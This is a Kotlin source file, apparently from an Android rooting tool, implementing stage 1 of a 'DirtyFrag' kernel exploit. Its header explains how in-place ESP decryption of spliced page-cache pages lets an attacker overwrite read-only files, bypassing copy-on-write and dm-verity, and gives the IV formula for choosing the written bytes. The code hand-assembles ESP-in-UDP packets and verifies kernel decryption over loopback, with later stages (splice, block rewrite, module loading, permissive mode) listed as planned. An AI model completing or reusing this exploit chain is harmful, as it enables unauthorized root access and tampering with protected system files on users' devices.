package cn.nanoturtle.rootmys9280.manager.rootmy.dirtyfrag

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.os.Build
import android.util.Log
import java.io.FileInputStream
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.Mac
import javax.crypto.spec.IvParameterSpec
import javax.crypto.spec.SecretKeySpec

/**
 * DirtyFrag engine—userspace implementation (alpha phase: implementation stage 1).
 *
 * ## Principle (in one sentence)
 *
 * When the Android kernel **decrypts an AES-CBC ESP-in-UDP packet in place**, if its payload is
 * a **page-cache page** attached by `splice()` (the UDP datagram assembly path does not set
 * `SKBFL_SHARED_FRAG`), the decryption result is **written directly into that file's page cache**—
 * without write permission and bypassing COW and dm-verity.
 *
 * Therefore, construct an IV so the decrypted output equals the desired content (one block):
 *
 * ```
 * IV = AES_ECB_DEC(key, C_old) XOR C_new
 * ```
 *
 * ## Why the ESP packet must be assembled manually
 *
 * `IpSecTransform` makes the kernel automatically encrypt outbound packets on a socket, but
 * **the kernel generates a random IV**, so the decryption result cannot be controlled. Instead,
 * use the kernel SA for inbound processing (the desired side effect occurs during decryption),
 * manually assemble the outbound packet (with our chosen IV), and send it through a regular UDP
 * socket to the encapsulation port bound to the SA.
 *
 * ## Implementation stages
 *
 * | Stage | Description | Status |
 * |---|---|---|
 * | 1 | ESP loopback: SA set up, packet assembled correctly, kernel can decrypt | <- this file |
 * | 2 | Attach page with splice (requires native code) | Not implemented |
 * | 3 | Block rewrite (milestone) | Not implemented |
 * | 4+ | Page-read trampoline / LKM / modprobe / permissive / ksud | Not implemented |
 *
 * Stage 1 runs entirely with app permissions (only INTERNET is required), cannot harm the
 * system on failure, and is independent of kernel version, so it comes first. Passing confirms
 * the SA parameters, ESP layout, and ICV coverage are all correct; adding splice later only
 * changes the payload source from an app-created buffer to a file page.
 */
object DirtyFragEngine {

    private const val TAG = "DirtyFragEngine"

    private const val ESP_HEADER_LEN = 8 // SPI(4) + Seq(4)
    private const val IV_LEN = 16
    /**
     * Candidate ICV lengths (bytes). xfrm authsize must exactly match the SA; otherwise ICV
     * verification fails, the kernel increments XfrmInStateProtoError, and silently drops the
     * packet on our socket. Testing in FEASIBILITY_VERDICT.md recorded 16, so try that first,
     * then fall back to 12.
     */
    private val ICV_CANDIDATES = intArrayOf(16, 12)

    /** ESP NextHeader: 59 = No Next Header (used for loopback probes with no inner protocol). */
    private const val NEXT_HEADER_NO_NEXT = 59

    private const val RECV_TIMEOUT_MS = 3000L

    /** Result of stage 1. */
    data class Step1Result(
        val ok: Boolean,
        val detail: String,
        val log: List<String>,
    )

    /** Whether the engine is available (IpSecManager UDP encapsulation is supported from API 28). */
    fun isAvailable(): Boolean = Build.VERSION.SDK_INT >= Build.VERSION_CODES.P

    /**
     * Implementation stage 1: ESP loopback.
     *
     * Allocate a UDP encapsulation socket and bind the SA (receiver), then send a **manually
     * assembled** ESP packet through a regular UDP socket. If the kernel decrypts it successfully
     * with the SA, the receiver reads back our plaintext, proving that the ESP layout,
     * Padding/PadLen/NextHdr, and ICV coverage are all correct.
     */
    fun verifyEspLoopback(context: Context): Step1Result {
        val log = ArrayList<String>()
        fun step(s: String) {
            Log.i(TAG, s)
            log += s
        }

        if (!isAvailable()) return Step1Result(false, "Android 9+ (API 28) is required", log)

        val ipSecManager =
            context.getSystemService(Context.IPSEC_SERVICE) as? IpSecManager
                ?: return Step1Result(false, "IpSecManager unavailable", log)

        // First run a **regular UDP -> regular UDP** control test:
        // it verifies the send path itself (local loopback, DatagramPacket, byte count).
        // If this packet is not received, the issue is on the sender side. If it works but the
        // ESP packet is not received, the issue is in UDP encapsulation, the SA, or xfrm handling.
        run {
            var rx: DatagramSocket? = null
            var tx: DatagramSocket? = null
            try {
                rx = DatagramSocket(0, InetAddress.getByName("127.0.0.1"))
                rx.soTimeout = 2000
                val payload = "RMF-PLAIN-UDP-PROBE".toByteArray()
                tx = DatagramSocket()
                tx.send(
                    DatagramPacket(
                        payload, payload.size,
                        InetAddress.getByName("127.0.0.1"), rx.localPort,
                    )
                )
                val buf = ByteArray(512)
                val pkt = DatagramPacket(buf, buf.size)
                rx.receive(pkt)
                val got = buf.copyOf(pkt.length)
                step(
                    "Control test (regular UDP $rx.localPort): " +
                        if (got.contentEquals(payload)) "send/receive OK ✓ (send path works)"
                        else "received, but content did not match ✗"
                )
            } catch (t: Throwable) {
                step("Control test (regular UDP) failed: ${t.javaClass.simpleName}: ${t.message}")
            } finally {
                runCatching { tx?.close() }
                runCatching { rx?.close() }
            }
        }

        // authsize must exactly match the SA, but the API accepts truncLenBits and the effective
        // value may differ (depending on xfrm backend behavior). Try candidates one by one,
        // rebuilding the SPI/SA/socket set each time (authsize cannot be changed after SA creation).
        var last: Step1Result? = null
        for (icvLen in ICV_CANDIDATES) {
            val r = tryOneAuthsize(context, ipSecManager, icvLen)
            r.log.forEach { log += it }
            if (r.ok) return Step1Result(true, r.detail, log)
            last = r
            // Only retry with another authsize if the packet was not received (the kernel silently
            // drops packets when the ICV does not match).
            if (!r.detail.contains("receive timeout")) return Step1Result(false, r.detail, log)
        }
        return last ?: Step1Result(false, "All authsize candidates failed", log)
    }

    /** Run a complete ESP loopback test with the given authsize. */
    private fun tryOneAuthsize(
        context: Context,
        ipSecManager: IpSecManager,
        icvLen: Int,
    ): Step1Result {
        val log = ArrayList<String>()
        fun step(s: String) {
            Log.i(TAG, s)
            log += s
        }
        step("-- Trying authsize=$icvLen bytes (${icvLen * 8} bits) --")

        val rng = SecureRandom()
        val cryptKey = ByteArray(16).also { rng.nextBytes(it) } // AES-128-CBC
        val authKey = ByteArray(32).also { rng.nextBytes(it) } // HMAC-SHA256

        var encapSocket: IpSecManager.UdpEncapsulationSocket? = null
        var transform: IpSecTransform? = null
        var spi: IpSecManager.SecurityParameterIndex? = null
        var sender: DatagramSocket? = null
        val loopback = InetAddress.getByName("127.0.0.1")

        try {
            // 1) Allocate an SPI (our manually assembled packet must use the same SPI for the kernel to accept it).
            spi = ipSecManager.allocateSecurityParameterIndex(loopback)
            step("1. SPI allocated: 0x${spi.spi.toString(16)}")

            // 2) Allocate a UDP encapsulation socket (use the no-argument overload to let the
            // system assign a random port). Do not pass 0: openUdpEncapsulationSocket(int)
            // validates the port range and throws "Specified port must be a valid port number!".
            encapSocket = ipSecManager.openUdpEncapsulationSocket()
            val encapPort = encapSocket.port
            step("2. UDP encapsulation socket: port=$encapPort")

            // 2.5) Create and bind the sender socket first: its port will be the SA's encapsulation remotePort.
            sender = DatagramSocket(0, loopback)
            sender.soTimeout = RECV_TIMEOUT_MS.toInt()
            val senderPort = sender.localPort
            step("2.5 Send socket bound: port=$senderPort")

            // 3) Create a transport-mode SA (AES-CBC + HMAC-SHA256) and **declare IPv4 UDP encapsulation**.
            //
            //    setIpv4Encapsulation is essential: without it, the SA is only a regular
            //    transport-mode SA and the kernel does not associate it with the UDP
            //    encapsulation socket. Packets sent to the encapsulation port then do not enter
            //    xfrm4_udp_encap_rcv and xfrm statistics remain unchanged (confirmed in testing).
            //    remotePort is the **peer's encapsulation port**. In the loopback test, the peer
            //    is this device's encapsulation socket, so use encapPort. The sender port was
            //    mistakenly used before, causing the kernel-encrypted control packet to be sent
            //    to a port with no ESP processing.
            transform =
                IpSecTransform.Builder(context)
                    .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, cryptKey))
                    .setAuthentication(
                        IpSecAlgorithm(IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, icvLen * 8)
                    )
                    .setIpv4Encapsulation(encapSocket, encapPort)
                    .buildTransportModeTransform(loopback, spi)
            step(
                "3. SA created: AES-CBC-128 + HMAC-SHA256-${icvLen * 8} (transport mode, " +
                    "ESP-in-UDP encapsulation remotePort=$encapPort)"
            )
            // buildTransportModeTransform(remote, spi) uses the SecurityParameterIndex we pass
            // here (IpSecTransform exposes no getSpi, so it cannot be read back).
            // If XfrmInNoStates increases, the kernel cannot find an SA for the packet SPI;
            // first check whether this SPI differs from the SA or the SPI object was released.
            val actualSpi = spi.spi
            step("3.1 Packet SPI=0x${actualSpi.toString(16)} (same as the SPI passed to the SA)")

            // 4) Do not call applyTransportModeTransform:
            //    it would install a transport-mode policy for the socket. ESP inbound processing
            //    on a UDP encapsulation socket already happens automatically via
            //    "port -> xfrm4_udp_encap_rcv -> look up SA by SPI", so no policy is needed.
            //    Installing one would cause a policy mismatch (XfrmInTmplMismatch increases in
            //    xfrm statistics) and drop the packet. The SA itself was installed by
            //    buildTransportModeTransform.
            step("4. Skipping applyTransportModeTransform (UDP encapsulation uses automatic SA lookup; see comment)")

            // 5) Assemble the ESP packet manually.
            val plaintext = "RMF-DIRTYFRAG-ESP-PROBE".toByteArray()
            val esp =
                buildEspPacket(
                    spi = actualSpi,
                    seq = 1,
                    plaintext = plaintext,
                    cryptKey = cryptKey,
                    authKey = authKey,
                    icvLen = icvLen,
                )
            step(
                "5. ESP packet constructed: ${esp.size} B (header $ESP_HEADER_LEN + IV $IV_LEN + " +
                    "ciphertext ${esp.size - ESP_HEADER_LEN - IV_LEN - icvLen} + ICV $icvLen)"
            )
            // For diagnostics, dump the packet and key so ICV/decryption can be recomputed
            // offline with openssl, distinguishing a cryptography bug from mismatched kernel
            // SA parameters (algorithm/authsize).
            step("DUMP esp=" + esp.joinToString("") { "%02x".format(it) })
            step("DUMP cryptKey=" + cryptKey.joinToString("") { "%02x".format(it) })
            step("DUMP authKey=" + authKey.joinToString("") { "%02x".format(it) })

            // 6) Send to the encapsulation port through a regular UDP socket (bypassing SA
            // outbound encryption). sender was bound in step 2.5 and its port was declared
            // as remotePort in the SA.
            sender.send(DatagramPacket(esp, esp.size, loopback, encapPort))
            step("6. Sent ${esp.size} B from $senderPort to encapsulation port $encapPort")

            // 7) Read from the encapsulation socket: after kernel decryption, this should be the original plaintext.
            val got = readFromEncap(encapSocket)
            if (got == null) {
                // If the manual packet was not accepted, run a **control test** with kernel
                // outbound encryption through the same SA and encapsulation socket.
                //   Control succeeds = SA and local ESP path work; the manual packet does not
                //   match kernel expectations.
                //   Control also fails = problem with the SA parameters or encapsulation socket.
                step("Manual packet not accepted; running kernel-encryption control test...")
                val probe = "RMF-KERNEL-ENCAP-PROBE".toByteArray()
                try {
                    ipSecManager.applyTransportModeTransform(
                        sender,
                        IpSecManager.DIRECTION_OUT,
                        transform,
                    )
                    sender.send(DatagramPacket(probe, probe.size, loopback, encapPort))
                    val got2 = readFromEncap(encapSocket)
                    step(
                        "Control test (kernel encryption): " +
                            if (got2 != null && got2.contentEquals(probe))
                                "success ✓ SA and ESP path work; the manual packet assembly is at fault"
                            else if (got2 != null)
                                "received ${got2.size} B but content did not match: ${got2.joinToString(" ") { "%02x".format(it) }}"
                            else "also timed out ✗ SA parameters or encapsulation socket may be at fault"
                    )
                } catch (t: Throwable) {
                    step("Control test (kernel encryption) error: ${t.javaClass.simpleName}: ${t.message}")
                }
                return Step1Result(false, "Receive timeout: kernel did not decrypt the ESP packet (SA inactive or packet format mismatch)", log)
            }
            step("7. Read back ${got.size} B: ${got.joinToString(" ") { "%02x".format(it) }}")

            return if (got.contentEquals(plaintext)) {
                step("✔ Byte-for-byte match with plaintext—ESP layout and ICV are correct; kernel decryption path works")
                Step1Result(true, "ESP loopback succeeded (${got.size} B plaintext)", log)
            } else {
                Step1Result(false, "Read-back content does not match plaintext (length ${got.size}, expected ${plaintext.size})", log)
            }
        } catch (t: Throwable) {
            step("✗ Error: ${t.javaClass.simpleName}: ${t.message}")
            return Step1Result(false, "${t.javaClass.simpleName}: ${t.message}", log)
        } finally {
            runCatching { sender?.close() }
            runCatching { transform?.close() }
            runCatching { encapSocket?.close() }
            runCatching { spi?.close() }
        }
    }

    /**
     * Construct a complete ESP-in-UDP packet (RFC 4303 layout).
     *
     * ```
     * [ SPI(4) | Seq(4) | IV(16) | ciphertext(16*n) | ICV(12) ]
     * ```
     * Ciphertext = AES-CBC(key, IV) encrypts `payload + Padding + PadLen(1) + NextHdr(1)`;
     * ICV = HMAC-SHA256(authKey) over `[SPI .. end of ciphertext]`, truncated to 96 bits.
     *
     * Padding length is 1..16, making `payload + padding + 2` a multiple of 16 bytes
     * (PadLen and NextHdr are included in the count).
     */
    private fun buildEspPacket(
        spi: Int,
        seq: Int,
        plaintext: ByteArray,
        cryptKey: ByteArray,
        authKey: ByteArray,
        icvLen: Int,
        iv: ByteArray = ByteArray(IV_LEN).also { SecureRandom().nextBytes(it) },
    ): ByteArray {
        val rem = (plaintext.size + 2) % 16
        val padLen = if (rem == 0) 0 else 16 - rem
        val padding = ByteArray(padLen) { (it + 1).toByte() }

        val toEncrypt = ByteArray(plaintext.size + padding.size + 2)
        plaintext.copyInto(toEncrypt, 0)
        padding.copyInto(toEncrypt, plaintext.size)
        toEncrypt[toEncrypt.size - 2] = padding.size.toByte() // PadLen
        toEncrypt[toEncrypt.size - 1] = NEXT_HEADER_NO_NEXT.toByte() // NextHdr

        val cipher = Cipher.getInstance("AES/CBC/NoPadding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(cryptKey, "AES"), IvParameterSpec(iv))
        val ciphertext = cipher.doFinal(toEncrypt)

        // ICV coverage: [SPI | Seq | IV | ciphertext].
        val espNoIcv = ByteArray(ESP_HEADER_LEN + IV_LEN + ciphertext.size)
        putIntBe(espNoIcv, 0, spi)
        putIntBe(espNoIcv, 4, seq)
        iv.copyInto(espNoIcv, ESP_HEADER_LEN)
        ciphertext.copyInto(espNoIcv, ESP_HEADER_LEN + IV_LEN)

        val mac = Mac.getInstance("HmacSHA256")
        mac.init(SecretKeySpec(authKey, "HmacSHA256"))
        val icvFull = mac.doFinal(espNoIcv)

        val esp = ByteArray(espNoIcv.size + icvLen)
        espNoIcv.copyInto(esp, 0)
        icvFull.copyInto(esp, espNoIcv.size, 0, icvLen)
        return esp
    }

    /**
     * Read one frame from the UDP encapsulation socket (already decrypted by the kernel),
     * with a timeout.
     *
     * Reading from FileDescriptor is **blocking**, and SO_RCVTIMEO cannot be set on the socket
     * here. If the kernel silently drops our packet due to an ICV mismatch, a bare read blocks
     * forever (the previous version hung here). Read on a separate thread so the main thread
     * waits only up to timeoutMs.
     */
    private fun readFromEncap(
        socket: IpSecManager.UdpEncapsulationSocket,
        timeoutMs: Long = RECV_TIMEOUT_MS,
    ): ByteArray? {
        val fd = socket.fileDescriptor
        val buf = ByteArray(2048)
        val task = java.util.concurrent.FutureTask<Int> {
            // Do not close: the encapsulation socket still owns the fd, and closing it here
            // would cause a second close in finally.
            java.io.FileInputStream(fd).read(buf)
        }
        val worker = Thread(task, "dfr-esp-read")
        worker.isDaemon = true
        worker.start()
        return try {
            val n = task.get(timeoutMs, java.util.concurrent.TimeUnit.MILLISECONDS)
            if (n <= 0) null else buf.copyOf(n)
        } catch (t: java.util.concurrent.TimeoutException) {
            worker.interrupt()
            null
        } catch (t: Throwable) {
            null
        }
    }

    private fun putIntBe(dst: ByteArray, off: Int, v: Int) {
        dst[off] = (v ushr 24).toByte()
        dst[off + 1] = (v ushr 16).toByte()
        dst[off + 2] = (v ushr 8).toByte()
        dst[off + 3] = v.toByte()
    }
}
